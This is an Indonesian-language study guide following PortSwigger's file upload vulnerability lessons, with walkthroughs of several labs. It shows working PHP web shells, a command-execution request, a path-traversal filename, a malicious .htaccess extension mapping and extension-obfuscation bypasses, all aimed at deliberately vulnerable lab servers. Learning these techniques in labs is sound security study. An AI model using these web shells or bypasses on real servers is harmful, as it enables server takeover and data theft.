# File Upload Vulnerabilities — PortSwigger Web Security Academy

[🇬🇧 English](file-upload-en.md)

﷽

## Apa itu file upload vulnerabilities?

![file upload vulnerabilities](images/overview/file-upload.png)

File upload vulnerability terjadi ketika sebuah web server mengizinkan file diunggah ke filesystem-nya tanpa memvalidasi secara memadai hal-hal seperti nama, tipe, isi, atau ukurannya. Kegagalan menegakkan pembatasan dengan benar bisa berarti bahwa bahkan fungsi upload gambar paling dasar pun dapat dipakai untuk mengunggah file sembarang yang berpotensi berbahaya. Ini bahkan bisa mencakup file skrip server-side yang memungkinkan remote code execution.

Dalam beberapa kasus, tindakan mengunggah file itu sendiri sudah cukup untuk menimbulkan kerusakan. Serangan lain mungkin melibatkan HTTP request lanjutan untuk file tersebut, biasanya untuk memicu eksekusinya oleh server.

## Apa dampak dari file upload vulnerabilities?

Dampak dari file upload vulnerability umumnya bergantung pada dua faktor kunci:

- Aspek file mana yang gagal divalidasi dengan benar oleh website, entah itu ukuran, tipe, isi, dan sebagainya.
- Pembatasan apa yang diterapkan pada file setelah berhasil diunggah.

Pada skenario terburuk, tipe file tidak divalidasi dengan benar, dan konfigurasi server mengizinkan tipe file tertentu (seperti `.php` dan `.jsp`) untuk dieksekusi sebagai kode. Dalam kasus ini, penyerang berpotensi mengunggah file kode server-side yang berfungsi sebagai web shell, yang secara efektif memberi mereka kendali penuh atas server.

## Apa dampak dari file upload vulnerabilities? - Lanjutan

Jika nama file tidak divalidasi dengan benar, ini bisa memungkinkan penyerang menimpa file penting hanya dengan mengunggah file dengan nama yang sama. Jika server juga rentan terhadap directory traversal, ini bisa berarti penyerang bahkan mampu mengunggah file ke lokasi yang tidak terduga.

Kegagalan memastikan ukuran file berada dalam ambang yang diharapkan juga bisa memungkinkan bentuk serangan denial-of-service (DoS), di mana penyerang mengisi ruang disk yang tersedia.

## Bagaimana file upload vulnerabilities muncul?

Mengingat bahayanya yang cukup jelas, jarang ditemukan website di dunia nyata yang sama sekali tidak punya pembatasan apa pun terhadap file yang boleh diunggah pengguna. Yang lebih umum, developer menerapkan validasi yang mereka yakini kuat, tetapi entah memang cacat sejak awal atau mudah dilewati.

Sebagai contoh, mereka mungkin mencoba mem-blacklist tipe file berbahaya, tetapi gagal memperhitungkan perbedaan parsing saat memeriksa ekstensi file. Seperti blacklist apa pun, mudah pula secara tidak sengaja melewatkan tipe file yang lebih jarang dikenal yang tetap bisa berbahaya.

Dalam kasus lain, website mungkin mencoba memeriksa tipe file dengan memverifikasi properti yang mudah dimanipulasi penyerang menggunakan alat seperti Burp Proxy atau Repeater.

Pada akhirnya, bahkan langkah validasi yang kuat pun bisa diterapkan secara tidak konsisten di seluruh jaringan host dan direktori yang membentuk website, menghasilkan perbedaan yang bisa dieksploitasi.

## Bagaimana web server menangani permintaan file statis?

Sebelum kita melihat cara mengeksploitasi file upload vulnerability, penting bagi kamu untuk punya pemahaman dasar tentang bagaimana server menangani permintaan file statis.

Secara historis, website hampir seluruhnya terdiri dari file statis yang akan disajikan ke pengguna saat diminta. Akibatnya, path dari setiap request bisa dipetakan 1:1 dengan hierarki direktori dan file di filesystem server. Kini, website semakin dinamis dan path dari sebuah request sering kali tidak punya hubungan langsung dengan filesystem sama sekali. Meski begitu, web server tetap menangani permintaan untuk sebagian file statis, termasuk stylesheet, gambar, dan sebagainya.

## Bagaimana web server menangani permintaan file statis? - Lanjutan

Proses penanganan file statis ini masih sebagian besar sama. Pada suatu titik, server mem-parsing path dalam request untuk mengidentifikasi ekstensi file. Lalu server memakainya untuk menentukan tipe file yang diminta, biasanya dengan membandingkannya ke daftar pemetaan antara ekstensi dan MIME type yang telah dikonfigurasi sebelumnya. Apa yang terjadi selanjutnya tergantung pada tipe file dan konfigurasi server.

- Jika tipe file non-eksekutabel, seperti gambar atau halaman HTML statis, server mungkin cukup mengirim isi file ke klien dalam HTTP response.
- Jika tipe file eksekutabel, seperti file PHP, dan server dikonfigurasi untuk mengeksekusi file tipe ini, ia akan menetapkan variabel berdasarkan header dan parameter dalam HTTP request sebelum menjalankan skrip. Output yang dihasilkan kemudian mungkin dikirim ke klien dalam HTTP response.
- Jika tipe file eksekutabel, tetapi server tidak dikonfigurasi untuk mengeksekusi file tipe ini, ia umumnya akan merespons dengan error. Namun, dalam beberapa kasus, isi file mungkin tetap disajikan ke klien sebagai plain text. Salah konfigurasi semacam ini kadang bisa dieksploitasi untuk membocorkan source code dan informasi sensitif lainnya. Kamu bisa melihat contohnya di materi information disclosure kami.

> Tip: Header respons `Content-Type` bisa memberi petunjuk tentang tipe file yang menurut server telah disajikan. Jika header ini tidak diset secara eksplisit oleh kode aplikasi, biasanya ia berisi hasil pemetaan ekstensi file/MIME type.

Sekarang setelah kamu familiar dengan konsep kunci, mari kita lihat bagaimana kamu berpotensi mengeksploitasi jenis kerentanan ini.

## Eksploitasi upload file tanpa pembatasan untuk menanam web shell

Dari sudut pandang keamanan, skenario terburuk yang mungkin adalah ketika sebuah website mengizinkanmu mengunggah skrip server-side, seperti file PHP, Java, atau Python, dan juga dikonfigurasi untuk mengeksekusinya sebagai kode. Ini membuat pembuatan web shell sendiri di server menjadi sepele.

> Webshell: Web shell adalah skrip berbahaya yang memungkinkan penyerang mengeksekusi command sembarang pada web server jarak jauh hanya dengan mengirim HTTP request ke endpoint yang tepat.

Jika kamu berhasil mengunggah web shell, kamu secara efektif punya kendali penuh atas server. Ini berarti kamu bisa membaca dan menulis file sembarang, meng-exfiltrate data sensitif, bahkan memakai server untuk mempivot serangan terhadap infrastruktur internal maupun server lain di luar jaringan. Sebagai contoh, one-liner PHP berikut bisa dipakai untuk membaca file sembarang dari filesystem server:

```php
<?php echo file_get_contents('/path/to/target/file'); ?>
```
Setelah diunggah, mengirim request untuk file berbahaya ini akan mengembalikan isi file target dalam response.

Web shell yang lebih serbaguna mungkin terlihat seperti ini:

```php
<?php echo system($_GET['command']); ?>
```
Skrip ini memungkinkanmu mengirim command sistem sembarang via parameter query sebagai berikut:

```
GET /example/exploit.php?command=id HTTP/1.1
```

### Lab: Remote code execution via web shell upload

Lab ini berisi fungsi upload gambar yang rentan. Fungsi ini tidak melakukan validasi apa pun pada file yang diunggah pengguna sebelum menyimpannya di filesystem server.

<details>
<summary>Detail lab, screenshot & walkthrough 0.1</summary>

Untuk menyelesaikan lab, unggah web shell PHP dasar lalu gunakan untuk meng-exfiltrate isi file `/home/carlos/secret`. Submit secret ini menggunakan tombol yang disediakan di banner lab.

Kamu bisa login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`

**Screenshots:**

![Halaman login — lab: RCE via web shell upload (belum selesai)](images/lab-0.1-remote-code-execution-via-web-shell-upload/01-login.png)

![My Account — login sebagai wiener:peter](images/lab-0.1-remote-code-execution-via-web-shell-upload/02-my-account.png)

![Buat payload exploit.php di nvim — file_get_contents('/home/carlos/secret')](images/lab-0.1-remote-code-execution-via-web-shell-upload/03-payload-nvim.png)

![File picker — pilih exploit.php untuk diunggah](images/lab-0.1-remote-code-execution-via-web-shell-upload/04-file-picker.png)

![Upload avatar berhasil — tanpa validasi, file tersimpan](images/lab-0.1-remote-code-execution-via-web-shell-upload/05-avatar-uploaded.png)

![Message — 'The file avatars/exploit.php has been uploaded'](images/lab-0.1-remote-code-execution-via-web-shell-upload/06-uploaded-message.png)

![Burp HTTP history — request upload avatar tertangkap](images/lab-0.1-remote-code-execution-via-web-shell-upload/07-burp-history.png)

![Repeater — GET /files/avatars/exploit.php mengeksekusi shell](images/lab-0.1-remote-code-execution-via-web-shell-upload/08-repeater-request.png)

![My Account — lihat avatar yang diunggah](images/lab-0.1-remote-code-execution-via-web-shell-upload/09-my-account-view.png)

![Respons Burp — membocorkan /home/carlos/secret](images/lab-0.1-remote-code-execution-via-web-shell-upload/10-burp-response.png)

![Submit solution — tempel secret sebagai Answer](images/lab-0.1-remote-code-execution-via-web-shell-upload/11-submit-solution.png)

![Lab selesai — RCE via web shell upload](images/lab-0.1-remote-code-execution-via-web-shell-upload/12-solved.png)

##### Tutorial

1. Login `wiener:peter`, buka **My account**.
2. Buat payload `exploit.php` (via nvim):
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
3. Upload via **Avatar** → pilih `exploit.php`.
4. Di Burp → **Repeater** → `GET /files/avatars/exploit.php` → respons berisi secret.
5. Salin secret → **Submit solution** (Answer) → solved.

##### Referensi

<details>
<summary>1. How file upload vulnerabilities work! — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=rPdn88pO7x0
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. In this video, we are going to learn about ways on how to exploit file upload vulnerabilities.  

</details>

</details>

## Eksploitasi validasi file upload yang cacat

Di dunia nyata, kecil kemungkinan kamu menemukan website yang sama sekali tanpa proteksi terhadap serangan file upload seperti yang kita lihat di lab sebelumnya. Tetapi hanya karena ada pertahanan, bukan berarti pertahanan itu kuat. Kamu kadang masih bisa mengeksploitasi kelemahan pada mekanisme ini untuk mendapatkan web shell demi remote code execution.

### Validasi tipe file yang cacat

Saat mengirim form HTML, browser biasanya mengirim data yang disediakan dalam `POST` request dengan content type `application/x-www-form-urlencoded`. Ini cocok untuk mengirim teks sederhana seperti nama atau alamatmu. Namun, ini tidak sesuai untuk mengirim data biner dalam jumlah besar, seperti seluruh file gambar atau dokumen PDF. Dalam kasus ini, content type `multipart/form-data` lebih disukai.

### Validasi tipe file yang cacat - Lanjutan

Perhatikan form yang berisi field untuk mengunggah gambar, memberikan deskripsi, dan memasukkan username-mu. Mengirim form semacam itu mungkin menghasilkan request yang terlihat seperti ini:

```
POST /images HTTP/1.1
    Host: normal-website.com
    Content-Length: 12345
    Content-Type: multipart/form-data; boundary=---------------------------012345678901234567890123456

    ---------------------------012345678901234567890123456
    Content-Disposition: form-data; name="image"; filename="example.jpg"
    Content-Type: image/jpeg

    [...binary content of example.jpg...]

    ---------------------------012345678901234567890123456
    Content-Disposition: form-data; name="description"

    This is an interesting description of my image.

    ---------------------------012345678901234567890123456
    Content-Disposition: form-data; name="username"

    wiener
    ---------------------------012345678901234567890123456--
```
Seperti yang bisa kamu lihat, body pesan dipecah menjadi beberapa bagian terpisah untuk setiap input form. Setiap bagian berisi header `Content-Disposition`, yang memberi informasi dasar tentang field input yang terkait. Bagian-bagian individual ini juga dapat berisi header `Content-Type` mereka sendiri, yang memberi tahu server MIME type dari data yang dikirim menggunakan input ini.

### Validasi tipe file yang cacat - Lanjutan 1

Satu cara website mungkin mencoba memvalidasi upload file adalah dengan memeriksa bahwa header `Content-Type` spesifik-input ini cocok dengan MIME type yang diharapkan. Jika server hanya mengharapkan file gambar, misalnya, ia mungkin hanya mengizinkan tipe seperti `image/jpeg` dan `image/png`. Masalah bisa muncul ketika nilai header ini dipercaya secara implisit oleh server. Jika tidak ada validasi lanjutan yang dilakukan untuk memeriksa apakah isi file benar-benar cocok dengan MIME type yang seharusnya, pertahanan ini bisa dilewati dengan mudah menggunakan alat seperti Burp Repeater.

### Lab: Web shell upload via Content-Type restriction bypass

Lab ini berisi fungsi upload gambar yang rentan. Fungsi ini mencoba mencegah pengguna mengunggah tipe file tak terduga, tetapi mengandalkan pemeriksaan input yang bisa dikontrol pengguna untuk memverifikasinya.

<details>
<summary>Detail lab, screenshot & walkthrough 0.2</summary>

Untuk menyelesaikan lab, unggah web shell PHP dasar lalu gunakan untuk meng-exfiltrate isi file `/home/carlos/secret`. Submit secret ini menggunakan tombol yang disediakan di banner lab. Kamu bisa login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`

**Screenshots:**

![Halaman login — lab: bypass restriksi Content-Type (belum selesai)](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/01-login.png)

![My Account — login sebagai wiener:peter](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/02-my-account.png)

![File picker — pilih exploit.php](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/03-file-picker.png)

![My Account — sebelum upload](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/04-my-account.png)

![Upload ditolak — 'application/x-php tidak diizinkan' (hanya image/jpeg, image/png)](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/05-upload-rejected.png)

![Burp HTTP history — request upload tertangkap](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/06-burp-history.png)

![Repeater — request upload dengan Content-Type: application/x-php](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/07-repeater.png)

![Repeater — ubah Content-Type ke image/jpeg (bypass cek)](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/08-repeater-2.png)

![Repeater — GET /files/avatars/exploit.php mengembalikan secret](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/09-get-file.png)

![Submit solution — tempel secret sebagai Answer](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/10-submit.png)

![Lab selesai — bypass restriksi Content-Type](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/11-solved.png)

##### Tutorial

1. Login `wiener:peter`, buka **My account**.
2. Buat `exploit.php`: `<?php echo file_get_contents('/home/carlos/secret'); ?>`.
3. Upload via **Avatar** → ditolak (`application/x-php tidak diizinkan`).
4. Di Burp **Repeater**, ubah `Content-Type: application/x-php` → `image/jpeg`.
5. Kirim ulang → upload berhasil → `GET /files/avatars/exploit.php` → secret.
6. Submit secret → solved.

##### Referensi

<details>
<summary>2. Web Shell Upload via Content-Type Restriction Bypass — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=QHhn0-ermck
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. This lab attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this. To solve the lab, we'll upload a basic PHP web shell and use it to exfiltrate the contents of a "secret" file.

</details>

</details>

## Mencegah eksekusi file di direktori yang bisa diakses user

Meskipun jelas lebih baik mencegah tipe file berbahaya diunggah sejak awal, lapis pertahanan kedua adalah menghentikan server agar tidak mengeksekusi skrip apa pun yang lolos.

Sebagai tindakan pencegahan, server umumnya hanya menjalankan skrip yang MIME type-nya telah dikonfigurasi secara eksplisit untuk dieksekusi. Jika tidak, mereka mungkin hanya mengembalikan pesan error atau, dalam beberapa kasus, menyajikan isi file sebagai plain text sebagai gantinya:

```
GET /static/exploit.php?command=id HTTP/1.1
    Host: normal-website.com


    HTTP/1.1 200 OK
    Content-Type: text/plain
    Content-Length: 39

    <?php echo system($_GET['command']); ?>
```
## Mencegah eksekusi file di direktori yang bisa diakses user - Lanjutan

Perilaku ini berpotensi menarik tersendiri, karena merupakan cara untuk membocorkan source code, tetapi ia meniadakan setiap upaya membuat web shell.

Konfigurasi semacam ini sering berbeda antar direktori. Direktori tempat file buatan pengguna diunggah kemungkinan punya kontrol jauh lebih ketat daripada lokasi lain di filesystem yang diasumsikan di luar jangkauan pengguna akhir. Jika kamu bisa menemukan cara mengunggah skrip ke direktori berbeda yang seharusnya tidak berisi file buatan pengguna, server mungkin akan mengeksekusi skripmu juga.

> Tip: Web server sering memakai field `filename` dalam request `multipart/form-data` untuk menentukan nama dan lokasi tempat file harus disimpan.

Kamu juga perlu memperhatikan bahwa meskipun kamu mungkin mengirim semua request ke nama domain yang sama, ini sering kali menunjuk ke server reverse proxy semacam load balancer. Request-mu sering kali ditangani oleh server tambahan di balik layar, yang mungkin juga dikonfigurasi berbeda.

### Lab: Web shell upload via path traversal

Lab ini berisi fungsi upload gambar yang rentan. Server dikonfigurasi untuk mencegah eksekusi file buatan pengguna, tetapi pembatasan ini bisa dilewati dengan mengeksploitasi kerentanan sekunder.

<details>
<summary>Detail lab, screenshot & walkthrough 0.3</summary>

Untuk menyelesaikan lab, unggah web shell PHP dasar lalu gunakan untuk meng-exfiltrate isi file `/home/carlos/secret`. Submit secret ini menggunakan tombol yang disediakan di banner lab. Kamu bisa login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`.

**Screenshots:**

![Halaman login — lab: path traversal (belum selesai)](images/lab-0.3-web-shell-upload-via-path-traversal/01-login.png)

![My Account — login sebagai wiener:peter](images/lab-0.3-web-shell-upload-via-path-traversal/02-my-account.png)

![Folder payload — collect-secret.php siap](images/lab-0.3-web-shell-upload-via-path-traversal/03-payload-folder.png)

![Upload pertama — file tersimpan di avatars/ (tidak dieksekusi)](images/lab-0.3-web-shell-upload-via-path-traversal/04-first-upload-avatar-dir.png)

![Burp HTTP history — request upload avatar](images/lab-0.3-web-shell-upload-via-path-traversal/05-http-history.png)

![Repeater — POST /my-account/avatar](images/lab-0.3-web-shell-upload-via-path-traversal/06-repeater-post-avatar.png)

![Body request — field filename di multipart form](images/lab-0.3-web-shell-upload-via-path-traversal/07-request-body-filename.png)

![Lab belum selesai — avatar tidak tereksekusi di avatars/](images/lab-0.3-web-shell-upload-via-path-traversal/08-lab-not-solved.png)

![Upload — avatars/collect-secret.php tersimpan](images/lab-0.3-web-shell-upload-via-path-traversal/09-uploaded-collect-secret.png)

![Burp HTTP history (2) — percobaan upload kedua](images/lab-0.3-web-shell-upload-via-path-traversal/10-http-history-2.png)

![Payload — isi collect-secret.php (file_get_contents)](images/lab-0.3-web-shell-upload-via-path-traversal/11-payload-editor.png)

![Request — filename='../collect-secret.php' (path traversal)](images/lab-0.3-web-shell-upload-via-path-traversal/12-filename-traversal.png)

![Respons — Not Found (kedalaman traversal salah)](images/lab-0.3-web-shell-upload-via-path-traversal/13-response-not-found.png)

![Burp Decoder — periksa/encode payload](images/lab-0.3-web-shell-upload-via-path-traversal/14-decoder.png)

![Repeater — upload traversal diterima (200)](images/lab-0.3-web-shell-upload-via-path-traversal/15-repeater-traversal-upload.png)

![Repeater — GET /files/collect-secret.php mengeksekusi shell](images/lab-0.3-web-shell-upload-via-path-traversal/16-get-files-collect-secret.png)

![My Account — lihat avatar setelah traversal](images/lab-0.3-web-shell-upload-via-path-traversal/17-my-account-avatar.png)

![404 Not Found — percobaan path salah](images/lab-0.3-web-shell-upload-via-path-traversal/18-404-not-found.png)

![Secret — output file_get_contents (/home/carlos/secret)](images/lab-0.3-web-shell-upload-via-path-traversal/19-secret-extracted.png)

![My Account — refresh](images/lab-0.3-web-shell-upload-via-path-traversal/20-my-account.png)

![Lab selesai — upload path traversal](images/lab-0.3-web-shell-upload-via-path-traversal/21-lab-solved.png)

##### Tutorial

1. Login dengan `wiener:peter` dan buka **My account**.
2. Buat payload `collect-secret.php`:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
3. Sadap upload avatar (`POST /my-account/avatar`) dan kirim ke **Repeater**.
4. Ubah `filename` di body multipart untuk memakai path traversal:
   ```text
   filename="../collect-secret.php"
   ```
5. Kirim request — file tersimpan di luar `avatars/` (respons `200`).
6. Request `GET /files/collect-secret.php` — PHP mengeksekusi dan mengembalikan secret.
7. Submit secret di banner lab — **lab solved**.

##### Referensi

<details>
<summary>3. Web Shell Upload via Path Traversal — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=7mISCBhwcXM
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. This lab's server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a secondary vulnerability. To solve the lab, we'll upload a basic PHP web shell and use it to exfiltrate the contents of a "secret" file.

</details>

</details>

## Blacklist tipe file berbahaya yang tidak memadai

Salah satu cara yang lebih jelas untuk mencegah pengguna mengunggah skrip berbahaya adalah mem-blacklist ekstensi file yang berpotensi berbahaya seperti `.php`. Praktik blacklisting pada dasarnya cacat karena sulit secara eksplisit memblokir setiap kemungkinan ekstensi file yang bisa dipakai untuk mengeksekusi kode. Blacklist semacam itu kadang bisa dilewati dengan memakai ekstensi file alternatif yang lebih jarang dikenal tetapi tetap bisa dieksekusi, seperti `.php5`, `.shtml`, dan sebagainya.

### Menimpa konfigurasi server

Seperti yang kita bahas di bagian sebelumnya, server biasanya tidak akan mengeksekusi file kecuali telah dikonfigurasi untuk melakukannya. Sebagai contoh, sebelum server Apache akan mengeksekusi file PHP yang diminta klien, developer mungkin harus menambahkan direktif berikut ke file `/etc/apache2/apache2.conf` mereka:

```
LoadModule php_module /usr/lib/apache2/modules/libphp.so
    AddType application/x-httpd-php .php
```
Banyak server juga mengizinkan developer membuat file konfigurasi khusus dalam direktori individual untuk menimpa atau menambah satu atau lebih setelan global. Server Apache, misalnya, akan memuat konfigurasi spesifik-direktori dari file bernama `.htaccess` jika ada.

### Menimpa konfigurasi server - Lanjutan

Demikian pula, developer bisa membuat konfigurasi spesifik-direktori pada server IIS menggunakan file `web.config`. Ini mungkin mencakup direktif seperti berikut, yang dalam kasus ini mengizinkan file JSON disajikan ke pengguna:

```html
<staticContent>
    <mimeMap fileExtension=".json" mimeType="application/json" />
    </staticContent>
```
Web server memakai file konfigurasi semacam ini saat ada, tetapi kamu biasanya tidak diizinkan mengaksesnya menggunakan HTTP request. Namun, kamu kadang bisa menemukan server yang gagal mencegahmu mengunggah file konfigurasi berbahaya sendiri. Dalam kasus ini, bahkan jika ekstensi file yang kamu butuhkan di-blacklist, kamu mungkin bisa menipu server agar memetakan ekstensi file kustom sembarang ke MIME type yang eksekutabel.

### Lab: Web shell upload via extension blacklist bypass

Lab ini berisi fungsi upload gambar yang rentan. Ekstensi file tertentu di-blacklist, tetapi pertahanan ini bisa dilewati karena cacat fundamental pada konfigurasi blacklist ini.

<details>
<summary>Detail lab, screenshot & walkthrough 0.4</summary>

Untuk menyelesaikan lab, unggah web shell PHP dasar, lalu gunakan untuk meng-exfiltrate isi file `/home/carlos/secret`. Submit secret ini menggunakan tombol yang disediakan di banner lab. Kamu bisa login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`

>Petunjuk: Kamu perlu mengunggah dua file berbeda untuk menyelesaikan lab ini.

**Screenshots:**

![Halaman login — lab: bypass blacklist ekstensi (belum selesai)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/01-login.png)

![My Account — login sebagai wiener:peter](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/02-my-account.png)

![Folder payload — collect-secret.php + .htaccess](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/03-payload-folder.png)

![My Account — sebelum upload](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/04-my-account-2.png)

![Upload ditolak — 'Sorry, php files are not allowed'](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/05-php-not-allowed.png)

![Burp HTTP history — request upload](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/06-http-history.png)

![Repeater — POST /my-account/avatar (php diblokir)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/07-repeater-post-php.png)

![Upload .htaccess — 'addType application/x-httpd-php .133t' (200)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/08-htaccess-upload.png)

![Repeater — GET /files/avatars/.htaccess](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/09-get-htaccess.png)

![403 Forbidden — .htaccess tidak bisa diakses langsung](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/10-403-forbidden.png)

![Upload shell sebagai collect-secret.133t (dipetakan ke PHP via .htaccess)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/11-upload-133t.png)

![Repeater — GET /files/avatars/collect-secret.133t mengeksekusi](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/12-get-133t.png)

![Secret — output file_get_contents (/home/carlos/secret)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/13-secret.png)

![Submit solution — tempel secret sebagai Answer](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/14-answer-submit.png)

![Lab selesai — bypass blacklist ekstensi](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/15-lab-solved.png)

##### Tutorial

1. Login dengan `wiener:peter` dan buka **My account**.
2. Coba unggah `collect-secret.php` — server menolaknya (`Sorry, php files are not allowed`).
3. Unggah `.htaccess` kustom yang memetakan ekstensi sembarang ke PHP:
   ```apache
   addType application/x-httpd-php .133t
   ```
4. Unggah web shell dengan ekstensi itu, `collect-secret.133t`:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
5. Request `GET /files/avatars/collect-secret.133t` — `.htaccess` membuat Apache menjalankannya sebagai PHP.
6. Respons mengembalikan secret — submit di banner lab — **lab solved**.

##### Referensi

<details>
<summary>4. Web Shell Upload via Denylist Bypass! — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=b6R_DRT5CqQ
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. In this video, we are going to learn how we can bypass a denylist on an Apache web server.

</details>

</details>

### Mengaburkan ekstensi file

Bahkan blacklist paling lengkap pun berpotensi dilewati menggunakan teknik obfuscation klasik. Katakanlah kode validasi case sensitive dan gagal mengenali bahwa `exploit.pHp` sebenarnya adalah file `.php`. Jika kode yang subsequently memetakan ekstensi file ke MIME type tidak case sensitive, perbedaan ini memungkinkanmu menyelundupkan file PHP berbahaya melewati validasi yang mungkin akhirnya dieksekusi oleh server.

Kamu juga bisa mencapai hasil serupa menggunakan teknik berikut:

- Berikan beberapa ekstensi. Tergantung algoritma yang dipakai untuk mem-parsing nama file, file berikut mungkin diinterpretasikan sebagai file PHP atau gambar JPG: `exploit.php.jpg`
- Tambahkan karakter trailing. Beberapa komponen akan mem-strip atau mengabaikan whitespace, titik, dan sejenisnya di akhir: `exploit.php`.
- Coba URL encoding (atau double URL encoding) untuk titik, forward slash, dan backslash. Jika nilai tidak di-decode saat memvalidasi ekstensi file, tetapi kemudian di-decode server-side, ini juga bisa memungkinkanmu mengunggah file berbahaya yang seharusnya diblokir: `exploit%2Ephp`.
- Tambahkan titik koma atau karakter null byte URL-encoded sebelum ekstensi file. Jika validasi ditulis dalam bahasa tingkat tinggi seperti PHP atau Java, tetapi server memproses file menggunakan fungsi tingkat rendah di C/C++, misalnya, ini bisa menyebabkan perbedaan dalam apa yang diperlakukan sebagai akhir nama file: `exploit.asp;.jpg` atau `exploit.asp%00.jpg`.
- Coba karakter unicode multibyte, yang mungkin dikonversi menjadi null byte dan titik setelah konversi atau normalisasi unicode. Sequence seperti `xC0 x2E`, `xC4 xAE` atau `xC0 xAE` mungkin diterjemahkan menjadi `x2E` jika nama file di-parsing sebagai string UTF-8, tetapi kemudian dikonversi ke karakter ASCII sebelum dipakai dalam path.

### Mengaburkan ekstensi file - Lanjutan

Pertahanan lain melibatkan stripping atau penggantian ekstensi berbahaya untuk mencegah file dieksekusi. Jika transformasi ini tidak diterapkan secara rekursif, kamu bisa menempatkan string terlarang sedemikian rupa sehingga menghapusnya tetap meninggalkan ekstensi file yang valid. Sebagai contoh, perhatikan apa yang terjadi jika kamu mem-strip `.php` dari nama file berikut:

```
exploit.p.php
```
Ini hanyalah sebagian kecil dari sekian banyak cara memungkinkan untuk mengaburkan ekstensi file.

### Lab: Web shell upload via obfuscated file extension

Lab ini berisi fungsi upload gambar yang rentan. Ekstensi file tertentu di-blacklist, tetapi pertahanan ini bisa dilewati menggunakan teknik obfuscation klasik.

<details>
<summary>Detail lab, screenshot & walkthrough 0.5</summary>

Untuk menyelesaikan lab, unggah web shell PHP dasar, lalu gunakan untuk meng-exfiltrate isi file `/home/carlos/secret`. Submit secret ini menggunakan tombol yang disediakan di banner lab. Kamu bisa login ke akun sendiri menggunakan kredensial berikut: `wiener:peter`.

**Screenshots:**

![Halaman login — lab: ekstensi file terobfuskasi (belum selesai)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/01-login.png)

![My Account — login sebagai wiener:peter](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/02-my-account.png)

![Folder payload — collect-secret.php](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/03-payload-folder.png)

![My Account — sebelum upload](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/04-my-account-2.png)

![Upload ditolak — 'Sorry, only JPG & PNG files are allowed'](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/05-jpg-png-only.png)

![Burp HTTP history — request upload](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/06-http-history.png)

![Repeater — POST /my-account/avatar (php diblokir)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/07-repeater-post-php.png)

![Upload nama terobfuskasi — filename='collect-secret.php.jpg' (200)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/08-upload-php-jpg.png)

![Repeater — GET /files/avatars/collect-secret.php.jpg (disajikan sebagai gambar)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/09-get-php-jpg.png)

![Tidak dieksekusi — .jpg disajikan sebagai gambar, PHP tidak jalan](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/10-not-executed.png)

![Referensi — tabel ASCII (untuk %00 null byte)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/11-ascii-table.png)

![Upload dengan null byte — filename='collect-secret.php%00.jpg' (200)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/12-upload-nullbyte.png)

![Repeater — GET /files/avatars/collect-secret.php (jalan sebagai PHP)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/13-get-php.png)

![Secret — output file_get_contents (/home/carlos/secret)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/14-secret.png)

![My Account — refresh](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/15-my-account-3.png)

![Lab selesai — ekstensi file terobfuskasi](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/16-lab-solved.png)

##### Tutorial

1. Login dengan `wiener:peter` dan buka **My account**.
2. Coba unggah `collect-secret.php` — server menolaknya (`Sorry, only JPG & PNG files are allowed`).
3. Aburkan ekstensi agar blacklist hanya melihat `.jpg` di akhir:
   ```text
   filename="collect-secret.php.jpg"
   ```
